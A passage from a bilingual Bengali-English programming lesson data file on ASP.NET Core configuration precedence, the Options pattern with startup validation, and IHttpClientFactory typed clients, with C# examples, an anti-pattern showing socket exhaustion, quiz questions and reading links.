        bn: "প্রতিবার `new HttpClient()` করা মানে প্রতিবার অফিসে যাওয়ার জন্য নতুন গাড়ি কিনে অফিসের গেটে ফেলে আসা (পার্কিং লট = TCP পোর্ট ভরে যাবে!), আর চিরস্থায়ী `static HttpClient` মানে ২০ বছর আগের কাগজের ম্যাপ দিয়ে গাড়ি চালানো (রাস্তা/DNS বদলালেও জানতে পারবে না)। `IHttpClientFactory` হলো স্মার্ট ফ্লিট সার্ভিস যা গাড়ি রিইউজ করে আবার প্রতি ২ মিনিটে লাইভ GPS ম্যাপ রিফ্রেশ করে!",
        en: "`new HttpClient()` per call is buying a brand-new car for every trip and abandoning it in the parking lot (`TIME_WAIT` port exhaustion). A bare `static HttpClient` is driving forever with a printed map that never updates when roads move (stale DNS). `IHttpClientFactory` is a managed fleet that reuses vehicles while refreshing live GPS maps every two minutes.",
      },
    },
    predictPuzzle: {
      prompt: {
        bn: "আগে ভাবো: `appsettings.json`-এ `\"Weather\": { \"BaseUrl\": \"https://dev.api\" }` আছে, আর Docker কন্টেইনারে এনভায়রনমেন্ট ভ্যারিয়েবল দেওয়া আছে `Weather__BaseUrl=https://prod.api` (মাঝখানে ডাবল আন্ডারস্কোর `__`)। `options.Value.BaseUrl`-এ কোন URL পাওয়া যাবে?",
        en: "Predict first: `appsettings.json` defines `\"Weather\": { \"BaseUrl\": \"https://dev.api\" }`, and the Docker container sets environment variable `Weather__BaseUrl=https://prod.api` (double underscore). What value does `options.Value.BaseUrl` receive?",
      },
      answer: {
        bn: "**`https://prod.api`** পাওয়া যাবে! কারণ ১) Environment Variables স্তর `appsettings.json`-এর ওপর প্রাধান্য পায়, এবং ২) Linux/Docker-এ কোলন (`:`) অনেক শেলে অবৈধ হওয়ায় ASP.NET Core ডাবল আন্ডারস্কোর (`__`)-কে স্বয়ংক্রিয়ভাবে কনফিগারেশন সেকশন সেপারেটর `:` হিসেবে পড়ে।",
        en: "**`https://prod.api`**! Environment variables override JSON files in the default configuration stack, and ASP.NET Core automatically translates double underscores (`__`) into the hierarchical key separator (`:`) for cross-platform shell compatibility.",
      },
    },
    visualizerId: "dotnet-pipeline",
    visualizerIntro: {
      bn: "পাইপলাইন ভিজ্যুয়ালাইজারটি দেখো এবং ভাবো কীভাবে কনফিগারেশন স্টার্টআপে ভ্যালিডেট হয়ে DI-এর মাধ্যমে Typed `HttpClient` সার্ভিসগুলোতে প্রবাহিত হয়।",
      en: "Inspect the request pipeline below and picture validated `IOptions` and `IHttpClientFactory` Typed Clients being resolved cleanly from DI on each request.",
    },
    codeExample: {
      title: {
        bn: "Options Pattern (`ValidateOnStart`) + `IHttpClientFactory` Typed Client + `DelegatingHandler`",
        en: "Options Pattern (`ValidateOnStart`) + `IHttpClientFactory` Typed Client + `DelegatingHandler`",
      },
      description: {
        bn: "স্টার্টআপেই ভ্যালিডেটেড স্ট্রংলি-টাইপড অপশনস, লাইভ `IOptionsMonitor<T>`, এবং DNS-নিরাপদ Typed `HttpClient` (কাস্টম Auth হেডার হ্যান্ডলারসহ) দেখানো পূর্ণাঙ্গ .NET 8/9 উদাহরণ।",
        en: "A runnable .NET 8/9 API combining `ValidateDataAnnotations().ValidateOnStart()`, `IOptionsMonitor<T>`, and a Typed `HttpClient` backed by `IHttpClientFactory` and a `DelegatingHandler`.",
      },
      c: {
        code: `// This lesson focuses on ASP.NET Core Configuration, Options Pattern, and IHttpClientFactory.
#include <stdio.h>
int main(void) {
    printf("Open the C# tab for the runnable ASP.NET Core Options & HttpClientFactory example.\\n");
    return 0;
}`,
        note: {
          bn: "এই লেসনটি ASP.NET Core C#-কেন্দ্রিক (`csharp-only` মোডে C ট্যাব লুকানো থাকে)।",
          en: "This lesson is ASP.NET Core C#-focused (hidden in `csharp-only` mode).",
        },
        runCmd: "gcc note.c -o note && ./note",
      },
      rust: {
        code: `// This lesson focuses on ASP.NET Core Configuration, Options Pattern, and IHttpClientFactory.
// In Rust, reqwest::Client holds an internal connection pool (Arc) meant to be reused.
fn main() {
    println!("Open the C# tab for the runnable ASP.NET Core Options & HttpClientFactory example.");
}`,
        note: {
          bn: "এই লেসনটি ASP.NET Core C#-কেন্দ্রিক (`csharp-only` মোডে Rust ট্যাব লুকানো থাকে)।",
          en: "This lesson is ASP.NET Core C#-focused (hidden in `csharp-only` mode).",
        },
        runCmd: "rustc note.rs && ./note",
      },
      csharp: {
        code: `using System.ComponentModel.DataAnnotations;
using System.Net.Http.Json;
using Microsoft.Extensions.Options;

var builder = WebApplication.CreateBuilder(args);

// 1. Strongly-typed Options with fail-fast startup validation
builder.Services
    .AddOptions<ExchangeRateOptions>()
    .BindConfiguration(ExchangeRateOptions.SectionName)
    .ValidateDataAnnotations()
    .Validate(o => Uri.TryCreate(o.BaseUrl, UriKind.Absolute, out var uri) && uri.Scheme == "https",
              "ExchangeRate:BaseUrl must be a valid HTTPS URL.")
    .ValidateOnStart(); // Fails immediately on boot if config is invalid!

// 2. Register DelegatingHandler + Typed HttpClient via IHttpClientFactory
builder.Services.AddTransient<ApiKeyHeaderHandler>();

builder.Services.AddHttpClient<ExchangeRateClient>((sp, client) =>
    {
        var opts = sp.GetRequiredService<IOptions<ExchangeRateOptions>>().Value;
        client.BaseAddress = new Uri(opts.BaseUrl);
        client.Timeout = TimeSpan.FromSeconds(opts.TimeoutSeconds);
    })
    .AddHttpMessageHandler<ApiKeyHeaderHandler>()
    .SetHandlerLifetime(TimeSpan.FromMinutes(2)); // Refreshes DNS while pooling sockets!

var app = builder.Build();

app.MapGet("/api/v1/rates/{currency}", async (
    string currency,
    ExchangeRateClient rateClient,
    CancellationToken ct) =>
{
    var quote = await rateClient.GetRateAsync(currency, ct);
    return quote is not null ? TypedResults.Ok(quote) : TypedResults.NotFound();
});

app.Run();

// --- Options, DelegatingHandler & Typed Client ---
public sealed class ExchangeRateOptions
{
    public const string SectionName = "ExchangeRate";

    [Required, Url]
    public string BaseUrl { get; set; } = "https://api.example.com/";

    [Required, MinLength(8)]
    public string ApiKey { get; set; } = string.Empty;

    [Range(1, 30)]
    public int TimeoutSeconds { get; set; } = 5;
}

public sealed class ApiKeyHeaderHandler(IOptionsMonitor<ExchangeRateOptions> monitor)
    : DelegatingHandler
{
    protected override Task<HttpResponseMessage> SendAsync(
        HttpRequestMessage request,
        CancellationToken cancellationToken)
    {
        // IOptionsMonitor.CurrentValue always picks up rotated keys without restart!
        request.Headers.Add("X-Api-Key", monitor.CurrentValue.ApiKey);
        return base.SendAsync(request, cancellationToken);
    }
}

public sealed record RateQuote(string Currency, decimal RateToUsd);

public sealed class ExchangeRateClient(HttpClient http)
{
    public async Task<RateQuote?> GetRateAsync(string currency, CancellationToken ct)
    {
        using var response = await http.GetAsync($"v1/rates/{Uri.EscapeDataString(currency)}", ct);
        if (!response.IsSuccessStatusCode) return null;
        return await response.Content.ReadFromJsonAsync<RateQuote>(ct);
    }
}`,
        note: {
          bn: "খেয়াল করো: `ExchangeRateOptions:ApiKey` কখনোই `appsettings.json`-এ কমিট করবে না — ডেভে `dotnet user-secrets set \"ExchangeRate:ApiKey\" \"dev-secret-1234\"` এবং প্রোডাকশনে `ExchangeRate__ApiKey` এনভায়রনমেন্ট ভ্যারিয়েবল দাও!",
          en: "Never commit `ExchangeRate:ApiKey` into `appsettings.json`—set it locally via `dotnet user-secrets set \"ExchangeRate:ApiKey\" \"dev-secret-1234\"` and in production via the `ExchangeRate__ApiKey` environment variable or Key Vault.",
        },
        runCmd: "dotnet run",
      },
    },
    keyTakeaways: [
      {
        title: { bn: "সর্বশেষ কনফিগারেশন প্রোভাইডার জিতে যায়; সিক্রেট কখনো গিটে নয়", en: "Last configuration provider wins; secrets stay out of Git" },
        detail: {
          bn: "`appsettings.json` -> `appsettings.{Env}.json` -> User Secrets (Dev) -> Environment Variables (`__`) -> CLI args। API Key ও কানেকশন স্ট্রিং User Secrets বা ক্লাউড সিক্রেট ম্যানেজারে রাখো।",
          en: "Override JSON defaults with User Secrets locally and Environment Variables (`__`) or Key Vault in production.",
        },
      },
      {
        title: { bn: "`IOptions` (Singleton), `IOptionsSnapshot` (Scoped), `IOptionsMonitor` (Singleton + Live)", en: "Know the 3 Options interfaces by lifetime" },
        detail: {
          bn: "স্ট্যাটিক সেটিংসে `IOptions<T>`, প্রতি রিকোয়েস্টে কনসিস্টেন্ট লাইভ ভ্যালুতে `IOptionsSnapshot<T>`, আর Singleton/Background সার্ভিসে লাইভ রিলোডের জন্য `IOptionsMonitor<T>` ব্যবহার করো।",
          en: "Use `IOptions<T>` for static config, `IOptionsSnapshot<T>` for per-request consistency, and `IOptionsMonitor<T>` inside singletons or background workers needing live reloads.",
        },
      },
      {
        title: { bn: "`ValidateOnStart()` ভুল কনফিগারেশনকে বুট-টাইমেই আটকে দেয়", en: "`ValidateOnStart()` turns 3 AM outages into instant startup failures" },
        detail: {
          bn: "ডাটা অ্যানোটেশন ও কাস্টম `.Validate(...)` যোগ করে `.ValidateOnStart()` না দিলে ভুল URL বা ফাঁকা API Key নিয়ে অ্যাপ চুপচাপ চালু হয়ে যাবে।",
          en: "Always chain `.ValidateDataAnnotations().ValidateOnStart()` so broken deployments fail readiness checks immediately instead of failing live traffic.",
        },
      },
      {
        title: { bn: "`IHttpClientFactory` = পুলড সকেট + DNS রোটেশন", en: "`IHttpClientFactory` gives you pooled sockets AND fresh DNS" },
        detail: {
          bn: "প্রতি রিকোয়েস্টে `new HttpClient()` করলে `TIME_WAIT` সকেট ফুরিয়ে যায়, আর কাঁচা Singleton `HttpClient` DNS বদলালে দেখতে পায় না। Typed Client (`AddHttpClient<T>`) দুটোই সমাধান করে।",
          en: "Per-request `new HttpClient()` causes `TIME_WAIT` port exhaustion; bare static `HttpClient` ignores DNS updates. `AddHttpClient<T>` manages handler pooling and rotation automatically.",
        },
      },
    ],
    tradeoffs: [],
    quiz: [
      {
        id: "cs-cfg-q1",
        question: {
          bn: "একটি হট API এন্ডপয়েন্টের ভেতরে প্রতি রিকোয়েস্টে `using var client = new HttpClient();` লিখলে হাই ট্রাফিকে কী সমস্যা হয়?",
          en: "What production failure occurs when a hot API endpoint creates `using var client = new HttpClient();` on every request?",
        },
        options: [
          { bn: "ক্লায়েন্ট HTTPS ব্যবহার করতে পারে না", en: "The client cannot negotiate HTTPS" },
          { bn: "প্রতিবার `Dispose()` করায় TCP সকেট OS-এ `TIME_WAIT` অবস্থায় আটকে গিয়ে Ephemeral Port শেষ হয়ে যায় (**Socket Exhaustion**)", en: "Disposing each instance closes sockets into OS `TIME_WAIT`, eventually exhausting available ephemeral TCP ports (**Socket Exhaustion**)" },
          { bn: "`HttpClient` সবসময় `NullReferenceException` দেয়", en: "`HttpClient` always throws `NullReferenceException`" },
          { bn: "JSON সিরিয়ালাইজেশন বন্ধ হয়ে যায়", en: "JSON serialization stops working" },
        ],
        correctIndex: 1,
        explanation: {
          bn: "প্রতিটি `HttpClient` নিজস্ব `HttpMessageHandler`/সকেট পুল বানায়। `Dispose()` করলে TCP কানেকশন বন্ধ হয়ে OS কার্নেলে `TIME_WAIT`-এ ৬০–২৪০ সেকেন্ড থাকে, ফলে দ্রুত সব পোর্ট ফুরিয়ে `SocketException` আসে।",
          en: "Each `HttpClient` allocates its own handler and sockets. Disposing it puts sockets in `TIME_WAIT` for minutes, causing `SocketException (AddressAlreadyInUse)` under load.",
        },
      },
      {
        id: "cs-cfg-q2",
        question: {
          bn: "তাহলে `static readonly HttpClient Shared = new();` রাখলে (কোনো `PooledConnectionLifetime` না দিয়ে) ক্লাউড বা Kubernetes-এ কী নতুন সমস্যা দেখা দেয়?",
          en: "If you replace per-request `HttpClient` with a bare `static readonly HttpClient` (without setting `PooledConnectionLifetime`), what cloud issue arises?",
        },
        options: [
          { bn: "এটি থ্রেড-সেইফ নয়", en: "It is not thread-safe for concurrent `GetAsync` calls" },
          { bn: "এটি ওপেন রাখা TCP কানেকশনের জন্য পুরনো IP অ্যাড্রেস ধরে রাখে এবং **DNS পরিবর্তন (blue-green deploy / failover) ধরতে পারে না**", en: "Open pooled connections keep hitting the original resolved IP and **ignore DNS updates** during rollouts or failovers" },
          { bn: "এটি HTTP/1.1 সাপোর্ট করে না", en: "It does not support HTTP/1.1" },
        ],
        correctIndex: 1,
        explanation: {
          bn: "`HttpClient` কনকারেন্ট কলের জন্য থ্রেড-সেইফ, কিন্তু ডিফল্ট `SocketsHttpHandler` অসীম সময় কানেকশন ওপেন রাখলে ডাউনস্ট্রিম সার্ভিসের IP বদলালেও পুরনো IP-তেই রিকোয়েস্ট পাঠাতে থাকে। `IHttpClientFactory` বা `PooledConnectionLifetime` এটি সমাধান করে।",
          en: "Without periodic handler rotation (`IHttpClientFactory`) or `SocketsHttpHandler.PooledConnectionLifetime`, long-lived keep-alive connections never re-query DNS.",
        },
      },
      {
        id: "cs-cfg-q3",
        question: {
          bn: "একটি **Singleton** ব্যাকগ্রাউন্ড সার্ভিসের ভেতরে তুমি চাও সার্ভার রিস্টার্ট না করেই `appsettings.json` পরিবর্তিত হলে নতুন রেট-লিমিট মান পড়তে। কোন Options ইন্টারফেসটি ইনজেক্ট করবে?",
          en: "Inside a **Singleton** background worker, you want to read live updates when `appsettings.json` changes without restarting the app. Which interface must you inject?",
        },
        options: [
          { bn: "`IOptions<T>`", en: "`IOptions<T>`" },
          { bn: "`IOptionsSnapshot<T>`", en: "`IOptionsSnapshot<T>`" },
          { bn: "`IOptionsMonitor<T>`", en: "`IOptionsMonitor<T>`" },
        ],
        correctIndex: 2,
        explanation: {
          bn: "`IOptions<T>` রিলোড করে না, আর `IOptionsSnapshot<T>` হলো Scoped (Singleton-এ ইনজেক্ট করলে Captive Dependency এরর হবে)। `IOptionsMonitor<T>` নিজেই Singleton এবং `.CurrentValue` + `OnChange()` দিয়ে লাইভ আপডেট দেয়।",
          en: "`IOptionsMonitor<T>` is registered as a Singleton, reads the latest configuration via `.CurrentValue`, and provides `OnChange` notifications.",
        },
      },
      {
        id: "cs-cfg-q4",
        question: {
          bn: "`AddOptions<T>().BindConfiguration(\"Payment\").ValidateDataAnnotations().ValidateOnStart()`-এ `.ValidateOnStart()` বাদ দিলে কী হয়?",
          en: "What happens if you omit `.ValidateOnStart()` from `AddOptions<T>().BindConfiguration(\"Payment\").ValidateDataAnnotations()`?",
        },
        options: [
          { bn: "ভ্যালিডেশন একেবারেই চলে না", en: "Validation never runs at all" },
          { bn: "অ্যাপটি ভুল কনফিগারেশন নিয়েই চালু হয়ে যাবে এবং প্রথমবার কোনো রিকোয়েস্টে `IOptions<T>.Value` অ্যাক্সেস করা হলে তবেই `OptionsValidationException` থ্রো হবে", en: "The app boots silently with broken config and only throws `OptionsValidationException` later when a request first accesses `IOptions<T>.Value`" },
          { bn: "কম্পাইলার ওয়ার্নিং দিয়ে বিল্ড বন্ধ করে দেবে", en: "The C# compiler fails the build" },
        ],
        correctIndex: 1,
        explanation: {
          bn: "ডিফল্টভাবে Options ভ্যালিডেশন লেজি (প্রথম `.Value` অ্যাক্সেসের সময় চলে)। `.ValidateOnStart()` যুক্ত করলে অ্যাপ স্টার্টআপেই ভ্যালিডেট হয়ে ফেল-ফাস্ট নিশ্চিত হয়।",
          en: "Options validation is lazy by default. `.ValidateOnStart()` runs an `IHostedService` check during startup so broken deployments fail immediately.",
        },
      },
      {
        id: "cs-cfg-q5",
        question: {
          bn: "লোকাল ডেভেলপমেন্টে একটি ডেটাবেস পাসওয়ার্ড বা API Key রাখতে সবচেয়ে নিরাপদ ASP.NET Core টুল কোনটি (যাতে সেটি কখনো Git-এ কমিট না হয়)?",
          en: "Which built-in .NET tool stores sensitive development API keys outside the project directory so they are never accidentally committed to Git?",
        },
        options: [
          { bn: "`appsettings.Development.json`", en: "`appsettings.Development.json`" },
          { bn: "Secret Manager (`dotnet user-secrets`)", en: "Secret Manager (`dotnet user-secrets`)" },
          { bn: "`launchSettings.json`", en: "`launchSettings.json`" },
        ],
        correctIndex: 1,
        explanation: {
          bn: "`dotnet user-secrets` সিক্রেটগুলোকে ইউজারের হোম প্রোফাইলে (`%APPDATA%/Microsoft/UserSecrets` বা `~/.microsoft/usersecrets`) রাখে — প্রোজেক্ট ফোল্ডারের বাইরে, ফলে Git-এ লিক হওয়ার ঝুঁকি থাকে না।",
          en: "Secret Manager stores secrets under the OS user profile directory completely outside the repository tree, while `appsettings.Development.json` and `launchSettings.json` are typically tracked in Git.",
        },
      },
    ],
    furtherReading: [
      {
        title: "Configuration in ASP.NET Core",
        author: "Microsoft Learn",
        section: { bn: "Default configuration providers & precedence order", en: "Default configuration providers & precedence order" },
        isFree: true,
        url: "https://learn.microsoft.com/en-us/aspnet/core/fundamentals/configuration/",
      },
      {
        title: "Options Pattern in ASP.NET Core",
        author: "Microsoft Learn",
        section: { bn: "IOptions vs. IOptionsSnapshot vs. IOptionsMonitor & ValidateOnStart", en: "IOptions vs. IOptionsSnapshot vs. IOptionsMonitor & ValidateOnStart" },
        isFree: true,
        url: "https://learn.microsoft.com/en-us/aspnet/core/fundamentals/configuration/options",
      },
      {
        title: "Make HTTP Requests Using IHttpClientFactory",
        author: "Microsoft Learn",
        section: { bn: "Typed clients, DelegatingHandlers, socket exhaustion & DNS rotation", en: "Typed clients, DelegatingHandlers, socket exhaustion & DNS rotation" },
        isFree: true,
        url: "https://learn.microsoft.com/en-us/aspnet/core/fundamentals/http-requests",
      },
    ],
    deepChapter: {
      primer: {
        title: {
          bn: "Configuration, Options ও HttpClient লাইফসাইকেলের ৫টি মূল শব্দ",
          en: "5 Essential Terms for Configuration, Options & HttpClient Lifecycle",
        },
        intro: {
          bn: "ক্লাউড-রেডি .NET সার্ভিস বানাতে কনফিগারেশন ও আউটবাউন্ড HTTP কল কীভাবে কাজ করে তা নিচের ৫টি ধারণায় স্পষ্ট হয়ে যাবে।",
          en: "Internalize these five mechanics to keep cloud deployments resilient and socket pools healthy.",
        },
        terms: [
          {
            term: "Configuration Precedence",
            meaning: {
              bn: "JSON -> Env-specific JSON -> User Secrets -> Env Vars (`__`) -> CLI Args ক্রমে মান ওভাররাইড হওয়ার নিয়ম।",
              en: "Priority layering where later providers (Env Vars, CLI args) override earlier ones (`appsettings.json`).",
            },
          },
          {
            term: "`IOptionsSnapshot` vs `IOptionsMonitor`",
            meaning: {
              bn: "দুটোই লাইভ রিলোড সাপোর্ট করে: Snapshot হলো Scoped (রিকোয়েস্ট-প্রতি), আর Monitor হলো Singleton (`OnChange` সহ)।",
              en: "Both reflect config reloads: `IOptionsSnapshot` is Scoped per request, while `IOptionsMonitor` is Singleton with `.CurrentValue` and `OnChange`.",
            },
          },
          {
            term: "`ValidateOnStart()`",
            meaning: {
              bn: "অ্যাপ স্টার্টআপেই সব অপশনস ভ্যালিডেট করে — ভুল থাকলে ট্রাফিক নেওয়ার আগেই ফেইল-ফাস্ট করে।",
              en: "Eagerly executes options validation during host startup instead of deferring failure to the first HTTP request.",
            },
          },
          {
            term: "TCP `TIME_WAIT` Socket Exhaustion",
            meaning: {
              bn: "বারবার `new HttpClient()` ডিসপোজ করলে বন্ধ সকেট OS-এ `TIME_WAIT`-এ জমে গিয়ে নতুন আউটবাউন্ড কলের পোর্ট ফুরিয়ে যাওয়া।",
              en: "Running out of OS ephemeral ports because rapid `new HttpClient()` disposal leaves thousands of sockets stranded in `TIME_WAIT`.",
            },
          },
          {
            term: "Typed Client & `DelegatingHandler`",
            meaning: {
              bn: "`AddHttpClient<T>()`-এর মাধ্যমে একটি ডেডিকেটেড ক্লাসে পুলড `HttpClient` ইনজেক্ট করা ও ক্রস-কাটিং হেডার/লগিং পাইপলাইন জোড়া।",
              en: "Injecting a factory-managed `HttpClient` into a dedicated service class wrapped with reusable `DelegatingHandler` middleware.",
            },
          },
        ],
      },
      naiveExample: {
        heading: {
          bn: "প্রোডাকশন কিলার: ম্যাজিক স্ট্রিং কনফিগ + প্রতি কলে `using var client = new HttpClient()`",
          en: "Production Killer: Magic-String Config + `using var client = new HttpClient()` Per Request",
        },
        intro: {
          bn: "নিচের কোডটি লোকাল ল্যাপটপে ১–২ জন ইউজার দিয়ে টেস্ট করলে চমৎকার কাজ করে, কিন্তু প্রোডাকশনে লোড বাড়লেই দুই দিক থেকে ভেঙে পড়ে।",
          en: "This code looks completely harmless during local testing with one user, yet causes two separate failures under real production load.",
        },
        lang: "csharp",
        code: `// ANTI-PATTERN: Magic strings + creating & disposing HttpClient inside a loop!
static async Task RunNaiveAsync(IConfiguration config)
{
    // Problem 1: Typo "BaseUrll" silently returns null until runtime crash!
    string baseUrl = config["Weather:BaseUrll"] ?? "https://example.com";

    // Problem 2: 500 concurrent requests = 500 sockets left in OS TIME_WAIT!
    for (int i = 0; i < 3; i++)
    {
        using var client = new HttpClient();
        client.BaseAddress = new Uri(baseUrl);
        Console.WriteLine($"Call #{i + 1} created fresh HttpClient -> socket enters TIME_WAIT on Dispose()");
    }
}

await RunNaiveAsync(new ConfigurationBuilder().Build());`,
        output: `Call #1 created fresh HttpClient -> socket enters TIME_WAIT on Dispose()
Call #2 created fresh HttpClient -> socket enters TIME_WAIT on Dispose()
Call #3 created fresh HttpClient -> socket enters TIME_WAIT on Dispose()`,
        whyItFailed: [
          {
            bn: "`config[\"Weather:BaseUrll\"]` টাইপো কম্পাইলার ধরতে পারে না — রানটাইমে চুপচাপ `null` হয়ে ভুল ফলব্যাক বা `NullReferenceException` দেয়।",
            en: "String-keyed `IConfiguration` typos bypass the compiler and fail silently or mid-request.",
          },
          {
            bn: "প্রতিটি `using var client = new HttpClient()` নতুন `SocketsHttpHandler` বানিয়ে কানেকশন খুলছে ও ডিসপোজ করছে — লোড এলেই OS-এর সব ephemeral পোর্ট `TIME_WAIT`-এ আটকে `SocketException` দেবে!",
            en: "Creating and disposing `HttpClient` in a hot path prevents connection pooling and exhausts ephemeral TCP ports under load.",
          },
        ],
      },
      microSteps: [
        {
          stepTitle: {
            bn: "ধাপ ১: Layered Configuration প্রিসিডেন্স হাতে-কলমে দেখা",
            en: "Step 1: Seeing Layered Configuration Precedence in Action",
          },
          explain: {
            bn: "ইন-মেমোরি বেস সেটিংসের ওপর এনভায়রনমেন্ট ওভাররাইড বসালে কীভাবে `:` সেপারেটর কাজ করে তা দেখো।",
            en: "Layer base settings beneath an override provider and observe how hierarchical keys (`Section:Key`) merge.",
          },
          lang: "csharp",
          code: `using Microsoft.Extensions.Configuration;

var baseSettings = new Dictionary<string, string?>
{
    ["Payment:BaseUrl"] = "https://sandbox.pay.local",
    ["Payment:TimeoutSeconds"] = "10",
};

var envOverrides = new Dictionary<string, string?>
{
    // In real OS env vars this is written Payment__BaseUrl
    ["Payment:BaseUrl"] = "https://api.pay.prod",
};

IConfiguration config = new ConfigurationBuilder()
    .AddInMemoryCollection(baseSettings)
    .AddInMemoryCollection(envOverrides) // Later provider wins!
    .Build();

Console.WriteLine($"BaseUrl: {config["Payment:BaseUrl"]}");
Console.WriteLine($"Timeout: {config["Payment:TimeoutSeconds"]}s");`,
          output: `BaseUrl: https://api.pay.prod
Timeout: 10s`,
          breakdown: [
            {
              bn: "শুধু `Payment:BaseUrl` ওভাররাইড হয়েছে; `Payment:TimeoutSeconds` আগের স্তর থেকে অক্ষত রয়ে গেছে।",
              en: "Keys merge selectively: `BaseUrl` was overridden while `TimeoutSeconds` remained inherited from the base layer.",
            },
            {
              bn: "ডেভেলপমেন্টে সিক্রেটের জন্য `dotnet user-secrets init` ও `dotnet user-secrets set \"Payment:ApiKey\" \"sk_test_...\"` ব্যবহার করো।",
              en: "Locally, `dotnet user-secrets set` injects secrets right after `appsettings.Development.json` without touching Git-tracked files.",
            },
          ],
        },
        {
          stepTitle: {
            bn: "ধাপ ২: `IOptions` বনাম `IOptionsSnapshot` বনাম `IOptionsMonitor`",
            en: "Step 2: Choosing Between `IOptions`, `IOptionsSnapshot` & `IOptionsMonitor`",
          },
          explain: {
            bn: "কনফিগারেশন বাইন্ড করে `ValidateDataAnnotations().ValidateOnStart()` যুক্ত করো এবং কোন সার্ভিসে কোন ইন্টারফেস নেবে তা স্পষ্ট করো।",
            en: "Bind strongly-typed options with fail-fast startup validation and pick the right options interface for each service lifetime.",
          },
          lang: "csharp",
          code: `using System.ComponentModel.DataAnnotations;
using Microsoft.Extensions.DependencyInjection;
using Microsoft.Extensions.Options;

public sealed class FeatureFlagsOptions
{
    [Required] public string Region { get; set; } = string.Empty;
    [Range(1, 1000)] public int MaxBatchSize { get; set; } = 50;
}

var services = new ServiceCollection();
services.AddOptions<FeatureFlagsOptions>()
    .Configure(o => { o.Region = "ap-southeast-1"; o.MaxBatchSize = 200; })
    .ValidateDataAnnotations()
    .ValidateOnStart();

using var sp = services.BuildServiceProvider();
var monitor = sp.GetRequiredService<IOptionsMonitor<FeatureFlagsOptions>>();
Console.WriteLine($"Region={monitor.CurrentValue.Region}, Batch={monitor.CurrentValue.MaxBatchSize}");`,
          output: `Region=ap-southeast-1, Batch=200`,
          breakdown: [
            {
              bn: "`Region` খালি বা `MaxBatchSize = 5000` দিলে `OptionsValidationException` থ্রো হবে — ভুল ডেপ্লয়মেন্ট শুরুতেই থেমে যাবে।",
              en: "Passing an empty `Region` or out-of-range `MaxBatchSize` immediately raises `OptionsValidationException`.",
            },
            {
              bn: "মনে রাখো: `IOptionsSnapshot<T>` শুধু Scoped/Transient সার্ভিসে ব্যবহার করবে; Singleton সার্ভিসে সবসময় `IOptionsMonitor<T>`!",
              en: "Rule of thumb: `IOptionsSnapshot<T>` for Scoped per-request reads, `IOptionsMonitor<T>` for Singletons.",
            },
          ],
        },
        {
          stepTitle: {
            bn: "ধাপ ৩: `IHttpClientFactory` ও Typed Client রেজিস্ট্রেশন",
            en: "Step 3: Building a Clean Typed Client With `IHttpClientFactory`",
          },
          explain: {
            bn: "`AddHttpClient<GitHubClient>()` ব্যবহার করলে `HttpClient` সরাসরি তোমার সার্ভিসে ইনজেক্ট হয়, এবং ফ্যাক্টরি নিচের `HttpMessageHandler` পুল ও ২-মিনিট DNS রোটেশন সামলায়।",
            en: "`AddHttpClient<GitHubClient>()` injects a configured `HttpClient` into a dedicated class while pooling and rotating underlying handlers automatically.",
          },
          lang: "csharp",
          code: `using Microsoft.Extensions.DependencyInjection;

public sealed class GitHubClient(HttpClient http)
{
    public Uri? BaseAddress => http.BaseAddress;
    public string UserAgent => http.DefaultRequestHeaders.UserAgent.ToString();
}

var services = new ServiceCollection();
services.AddHttpClient<GitHubClient>(client =>
{
    client.BaseAddress = new Uri("https://api.github.com/");
    client.DefaultRequestHeaders.UserAgent.ParseAdd("DotNetLearner/1.0");
    client.Timeout = TimeSpan.FromSeconds(10);
})
.SetHandlerLifetime(TimeSpan.FromMinutes(2)); // Rotates handler -> picks up DNS changes!

using var sp = services.BuildServiceProvider();
var gh = sp.GetRequiredService<GitHubClient>();
Console.WriteLine($"{gh.BaseAddress} | UA={gh.UserAgent}");`,
          output: `https://api.github.com/ | UA=DotNetLearner/1.0`,
          breakdown: [
            {
              bn: "Typed Client (`GitHubClient`) বাই-ডিফল্ট **Transient** হিসেবে রেজিস্টার হয়, কিন্তু তার নিচের TCP কানেকশন পুল (`HttpMessageHandler`) ফ্যাক্টরিতে শেয়ার ও পুল করা থাকে!",
              en: "The Typed Client itself is lightweight and Transient, while the expensive TCP socket pool inside its `HttpMessageHandler` is reused across calls.",
            },
            {
              bn: "এখন তোমার এন্ডপয়েন্ট `IHttpClientFactory` চেনে না — শুধু `GitHubClient` ইনজেক্ট করে, ফলে ইউনিট টেস্ট ও কোড স্ট্রাকচার অনেক পরিষ্কার।",
              en: "Consumers depend on `GitHubClient` (or `IGitHubClient`) rather than raw `HttpClient`, keeping URLs and headers encapsulated.",
            },
          ],
        },
        {
          stepTitle: {
            bn: "ধাপ ৪: `DelegatingHandler` দিয়ে ক্রস-কাটিং হেডার ও ল্যাটেন্সি লগিং",
            en: "Step 4: Cross-Cutting Correlation Headers & Logging via `DelegatingHandler`",
          },
          explain: {
            bn: "আউটবাউন্ড HTTP কলের জন্য `DelegatingHandler` হলো সার্ভার-সাইড মিডলওয়্যারের ঠিক প্রতিরূপ! প্রতিটি রিকোয়েস্টে `X-Trace-Id` জুড়ে দাও এবং রেসপন্স সময় মাপো।",
            en: "`DelegatingHandler` is outbound HTTP middleware: stamp correlation headers and measure upstream latency in one reusable class.",
          },
          lang: "csharp",
          code: `using System.Diagnostics;

public sealed class OutboundTimingHandler : DelegatingHandler
{
    protected override async Task<HttpResponseMessage> SendAsync(
        HttpRequestMessage request,
        CancellationToken cancellationToken)
    {
        request.Headers.TryAddWithoutValidation("X-Trace-Id", Guid.NewGuid().ToString("N"));
        var sw = Stopwatch.StartNew();

        var response = await base.SendAsync(request, cancellationToken);

        sw.Stop();
        Console.WriteLine($"HTTP {request.Method} {request.RequestUri} -> {(int)response.StatusCode} in {sw.ElapsedMilliseconds}ms");
        return response;
    }
}

// Register Transient (NEVER Singleton — handlers are pooled per client chain!):
// builder.Services.AddTransient<OutboundTimingHandler>();
// builder.Services.AddHttpClient<GitHubClient>().AddHttpMessageHandler<OutboundTimingHandler>();`,
          output: `HTTP GET https://api.github.com/users/dotnet -> 200 in 84ms`,
          breakdown: [
            {
              bn: "`DelegatingHandler` অবশ্যই **`AddTransient`** হিসেবে রেজিস্টার করতে হয় — `AddSingleton` দিলে একাধিক `HttpClient` চেইনে `InnerHandler` ওভাররাইট হয়ে ক্র্যাশ করবে!",
              en: "Always register `DelegatingHandler` as `Transient`; making it a Singleton breaks handler chaining across pooled clients.",
            },
            {
              bn: "পরবর্তী লেসনগুলোতে Polly রেজিলিয়েন্স (`AddStandardResilienceHandler`) ঠিক এই `DelegatingHandler` পাইপলাইনেই বসে রিট্রাই ও সার্কিট ব্রেকার চালায়।",
